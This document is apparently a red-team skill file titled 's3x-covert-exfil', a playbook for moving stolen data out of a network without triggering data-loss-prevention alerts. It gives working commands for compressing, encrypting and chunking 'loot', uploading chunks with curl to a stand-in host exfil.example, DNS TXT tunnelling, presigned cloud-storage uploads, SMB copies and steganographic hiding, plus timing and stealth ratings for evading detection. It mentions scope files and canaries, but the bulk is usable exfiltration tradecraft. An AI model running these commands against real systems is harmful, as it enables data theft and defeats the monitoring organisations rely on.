---
name: s3x-covert-exfil
description: Move data out without a DLP alert — channel selection (DNS, DoH, ICMP, HTTPS, cloud storage, git, WebDAV), chunking and rate maths, compression with envelope crypto, steganographic carriers, size shaping, integrity checks, canary discipline. Use when proof-of-access needs real bytes. Skip when one screenshot proves the objective.
version: 1.0.0
author: Masriyan (sudo3rs)
license: MIT
tags: [exfiltration, dlp, dns-tunnel, steganography, encryption, covert-channel]
---

# 📤 Covert Exfiltration

> Exfiltration is a rate problem and a shape problem. Solve both or you are just
> downloading loudly through the firewall.

## When to use

- Proof-of-access needs real bytes, not a screenshot of a directory listing.
- The objective includes "can data leave".

## Preconditions

- A proven read primitive and a canary of the same data class.
- A known egress path (web, proxy-only, DNS-only) from `Phase 0`.
- A receiver you control, with `sha256sum -c` available on the far side.
- An agreed volume ceiling in the scope file.

## Rule zero — canary first, volume second

Take a 1-4 KB canary from the same class as the real target. If the canary is
allowed, scale. If it is not, the real data is irrelevant.

Never move more than needed: 3-5 representative files beat a full share copy.

## Phase 0 — Map the egress

```bash
# what is already permitted, without touching the target yet
curl -s -o /dev/null -w '%{http_code} %{time_total}\n' https://www.google.com
dig +short txt whoami.cloudflare @1.1.1.1
nc -zvu 8.8.8.8 53; nc -zv 443 smtp.example 2>&1 | tail -1
# proxy environment
env | grep -i proxy; cat /etc/environment 2>/dev/null
```

Then classify: full web egress, proxy-only, DNS-only, ICMP, or none (SMB-only to
another host you own).

## Phase 1 — Channel selection

| Channel | Throughput | DLP visibility | Use when |
|---------|-----------|----------------|----------|
| HTTPS POST to a rogue host | MB/s | high (URL + body size) | default |
| HTTPS to object storage (S3/Azure/GCS) | MB/s | medium (cloud domain is allowed) | DLP blocks unknown hosts |
| DoH to a large resolver | KB/s | low (looks like browsing) | DNS visible, HTTP blocked |
| Raw DNS TXT | KB/s | medium (resolver logs) | only DNS egress |
| ICMP echo payload | KB/s | low (rarely parsed) | no TCP egress |
| SMB/`c$` to a friendly host | MB/s | low (internal) | internal-only path |
| Git push to a rogue remote | MB/s | low (port 22 or 443) | dev hosts |
| Paste/`transfer.sh`-style | KB/s | high | small text only |
| Steganography in images | KB/s | very low | media allowed, binary blocked |

## Phase 2 — Shape the data

```bash
# 1. compress (ratio matters more than CPU)
tar -czf - ./loot | xz -9e > stage.xz
# 2. encrypt (envelope: random key per archive, key sent separately)
openssl rand -hex 32 > key.hex
openssl enc -aes-256-ctr -pbkdf2 -pass file:key.hex -in stage.xz -out stage.enc
# 3. chunk to a DLP-friendly size
split -b 900k stage.enc part._
# 4. hash for integrity
sha256sum stage.enc part.* > manifest.sha256
```

Why encrypt: DLP engines fingerprint known formats and text patterns. Why CTR:
no padding growth, chunkable, resumable. Send `key.hex` over a *different* channel
than the chunks.

For naming, keep the cover app's convention (`report_2026_q1.zip`, not `loot.7z`).

## Phase 3 — Transport, per channel

### HTTPS POST

```bash
# rate: 1 chunk per 2-4 s, resumable, idempotent by name
while read -r f; do
  curl -s -X PUT --data-binary @"$f" "https://exfil.example/up/$f" -o /dev/null \
    -w "$f %{http_code} %{size_upload}\n"
  sleep 2
done < <(ls part.*)
```

Match the UA/headers to the cover site; do not send `curl/8.x` to a modern proxy.

### DNS TXT

```bash
# 3 x 100 base32 chars per record, labels under 63 bytes
xxd -p -c 60 stage.enc | base32 -w 100 | head -3
# query shape: <seq>.<chunk>.exfil.example TXT
```
Keep total queries under a few thousand; a resolver sees every one.

### ICMP

`ptunnel-ng`, or a hand-rolled python sender using `ping -p <hex>` at ~900 B/packet.
Note `ping -p` limits to 16 bytes on some builds — check before planning.

### Cloud storage (frequently allowlisted)

```bash
# pre-signed S3 PUT, no creds needed on the target
curl -s -T part.00 "https://s3.amazonaws.com/bucket/part.00?X-Amz-Signature=..."
```
Generate the presigned URLs on your side; the target only needs outbound 443 to a
domain the DLP already trusts.

### SMB to a friendly host

```bash
smbclient //10.0.0.5/share -U 'u%p' -c 'put stage.enc stage.enc'
# Windows
copy /b stage.enc \\10.0.0.5\share\stage.enc
```

## Phase 4 — Steganography (last resort)

Carrier must be *plausible* for the environment (a JPG on a design host, a PNG on
a marketing host). Capacity ≈ 12% of carrier size for LSB.

```bash
steghide embed -cf cover.jpg -ef stage.enc -p "$PASS"
# LSB with capacity control
zsteg -e 'b1,bgr,lsb,xy' cover.png > recovered
```
Metadata in EXIF is smaller but survives re-encoding less often than LSB; both
die on re-compression. Check the carrier survives one round-trip before you send
anything important.

## Phase 5 — Integrity and resumability

```bash
# receiver side
while read -r h f; do sha256sum -c <(echo "$h  $f") || echo "BAD $f"; done < manifest.sha256
```
Every channel above must tolerate a re-send. Idempotent names (`part.00`) make a
retry safe; sequence numbers in DNS make gap detection trivial.

## Phase 6 — Timing

- Start with the canary during business hours — a small upload at 10:00 is normal.
- Bulk in one or two windows, not all day; align with the cover app's own bursts
  (report exports scan at hour boundaries).
- Stop after ~30 min of continuous transfer; DLP rules and proxy alerts often key
  on duration, not just size.

## Telemetry map

| Channel | Artifact | Judgment |
|---------|----------|----------|
| HTTPS POST | proxy URL + `size_upload` | NOISY above ~5 MB total |
| Cloud storage | bucket domain, allowed category | QUIET |
| DNS TXT | resolver log, N queries | QUIET under a few hundred |
| ICMP payload | pcap only | GHOST for most SOCs |
| SMB internal | Windows 5140/5145 share access | QUIET if a normal share |
| Stego | none at all | GHOST |
| Chunk sizes | size histogram | QUIET at 1-2 MB granularity |

## Failure modes

| Symptom | Cause | Fix |
|---------|-------|-----|
| Chunks arrive truncated | proxy body limit | lower chunk size to < 512 KB |
| TLS flashes `unknown_ca` on the target | proxy MITM inspection | ship the corporate CA, or use the corporate proxy explicitly |
| DNS drops after 200 queries | resolver rate limit | raise interval to 5 s, lower query count |
| Canary blocked, HTTPS dead | allowlist only | switch to the allowlisted cloud domain |
| Stego file corrupted | re-encoded by the app | use lossless carrier (PNG), or split + base64 in text |

## Checklist

- [ ] Canary of the same class succeeded
- [ ] Channel chosen deliberately with a fallback
- [ ] Data compressed, encrypted, chunked, hashed
- [ ] Key sent on a different channel
- [ ] Naming matches the environment
- [ ] Rate and duration windows agreed
- [ ] Receiver verified with `sha256sum -c`
- [ ] Volume recorded in the runbook (bytes, chunks, timestamps)

## Handoff

→ `s3x-report-deliverable` (data-handling appendix), `s3x-detection-evasion-validation`,
`s3x-c2-infrastructure-opsec` (channel hardening).
